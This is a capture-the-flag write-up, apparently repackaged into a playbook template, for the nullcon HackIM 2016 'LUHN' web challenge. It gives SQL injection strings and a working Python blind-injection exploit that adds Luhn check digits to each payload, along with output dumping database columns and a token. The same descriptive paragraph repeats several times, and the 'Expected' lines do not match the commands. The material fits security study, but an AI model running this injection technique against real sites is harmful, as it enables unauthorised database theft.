# nullcon HackIM : LUHN

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-C7F1AFFB901DEC64`
> Repository: ctfs/write-ups-2016
> Original path: nullcon-hackim-2016/web/luhn-300/README.md
> Source: https://github.com/ctfs/write-ups-2016/blob/c7fa308d7bec1c276edaed93905e8605ed199aaf/nullcon-hackim-2016/web/luhn-300/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Nullcon Hackim 2016
**Difficulty:** 

## Description

by lanjelot The website consists of only one form that POSTs the cc parameter. Submitting the credit card number 4111111111111111 returns "Your CC has been compromised". Submitting a number with an invalid Luhn checksum (e.g. 4111411141114111) returns "Invalid CC". Submitting a number with a valid Luhn checksum (e.g. 4123123412341236) returns "We do not have your CC in our database". The cc parameter seems to be vulnerable to SQL injection because cc=4111111111111111' and 0=0-- returns "Your CC has been compromised". However sending ' or 1=1-- returns "Invalid CC". Looks like in order to exploit the SQL injection, our payload must have a valid Luhn checksum (i.e. 00 is valid but 11 isn't ).

## Concept

by lanjelot The website consists of only one form that POSTs the cc parameter. Submitting the credit card number 4111111111111111 returns "Your CC has been compromised". Submitting a number with an invalid Luhn checksum (e.g. 4111411141114111) returns "Invalid CC". Submitting a number with a valid Luhn checksum (e.g. 4123123412341236) returns "We do not have your CC in our database". The cc parameter seems to be vulnerable to SQL injection because cc=4111111111111111' and 0=0-- returns "Your CC has been compromised". However sending ' or 1=1-- returns "Invalid CC". Looks like in order to exploit the SQL injection, our payload must have a valid Luhn checksum (i.e. 00 is valid but 11 isn't ).

## Objective

Reproduce the documented solution for nullcon HackIM : LUHN and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Write-up
- Write-up (command 2)

## Tools

python

## Phases

### analysis: Write-up

by lanjelot The website consists of only one form that POSTs the cc parameter. Submitting the credit card number 4111111111111111 returns "Your CC has been compromised". Submitting a number with an invalid Luhn checksum (e.g. 4111411141114111) returns "Invalid CC". Submitting a number with a valid Luhn checksum (e.g. 4123123412341236) returns "We do not have your CC in our database". The cc parameter seems to be vulnerable to SQL injection because cc=4111111111111111' and 0=0-- returns "Your CC

```python
#!/usr/bin/env python

from albatar import *
from baluhn import generate
from urllib import quote

PROXIES = {} #'http': 'http://127.0.0.1:8082', 'https': 'http://127.0.0.1:8082'}
HEADERS = ['User-Agent: Mozilla/5.0']

def test_state_grep(headers, body, time):
  if 'Your CC has been compromised' in body:
    return 1
  else:
    return 0

def add_luhn(s):
  digits = filter(lambda c: c.isdigit(), s)

  # our payload must have an even number of digits otherwise the serve computes
  # a different checksum than us
  if len(digits) % 2 == 0:
    s += '0'
    digits += '0'

  return quote(s + generate(''.join(digits)))

def mysql_boolean():

  def make_requester():
    return Requester_HTTP(
      proxies = PROXIES,
      headers = HEADERS,
      url = 'http://{target_ip}/',
      body = 'cc=4111111111111111${injection}',
      method = 'POST',
      response_processor = test_state_grep,
      encode_payload = add_luhn,
      )

  template = "' and (ascii(substring((${query}),${char_pos},1))&${bit_mask})=${bit_mask} -- "

  return Method_bitwise(make_requester, template)

sqli = MySQL_Blind(mysql_boolean())

for r in sqli.exploit():
  print r
```

**Expected:** returns "Your CC has been compromised".

### analysis: Write-up (command 2)

by lanjelot The website consists of only one form that POSTs the cc parameter. Submitting the credit card number 4111111111111111 returns "Your CC has been compromised". Submitting a number with an invalid Luhn checksum (e.g. 4111411141114111) returns "Invalid CC". Submitting a number with a valid Luhn checksum (e.g. 4123123412341236) returns "We do not have your CC in our database". The cc parameter seems to be vulnerable to SQL injection because cc=4111111111111111' and 0=0-- returns "Your CC

```bash
python luhn.py --columns
21:35:21 albatar - Executing: ('SELECT COUNT(*) FROM information_schema.columns WHERE table_schema NOT IN ("information_schema","mysql","performance_schema")', 'SELECT CONCAT_WS(0x3a,table_schema,table_name,column_name) FROM information_schema.columns WHERE table_schema NOT IN ("information_schema","mysql","performance_schema") LIMIT ${row_pos},1')
21:35:22 albatar - count: 4
cccheck:cc:id
cccheck:cc:cc_number
cccheck:token:id
cccheck:token:<REDACTED_SECRET>
21:35:44 albatar - Time: 23.11 seconds
python luhn.py -D cccheck -T token -C value --dump
21:36:02 albatar - Executing: ('SELECT COUNT(*) FROM cccheck.token', 'SELECT CONCAT_WS(0x3a,value) FROM cccheck.token LIMIT ${row_pos},1')
21:36:04 albatar - count: 1
RIeVoh3eeahthu7Ee
21:36:08 albatar - Time: 6.31 seconds
```

**Expected:** returns "Your CC has been compromised".

## Source

- Repository: `ctfs/write-ups-2016`
- Path: `nullcon-hackim-2016/web/luhn-300/README.md`
- Commit: `c7fa308d7bec1c276edaed93905e8605ed199aaf`
- URL: https://github.com/ctfs/write-ups-2016/blob/c7fa308d7bec1c276edaed93905e8605ed199aaf/nullcon-hackim-2016/web/luhn-300/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
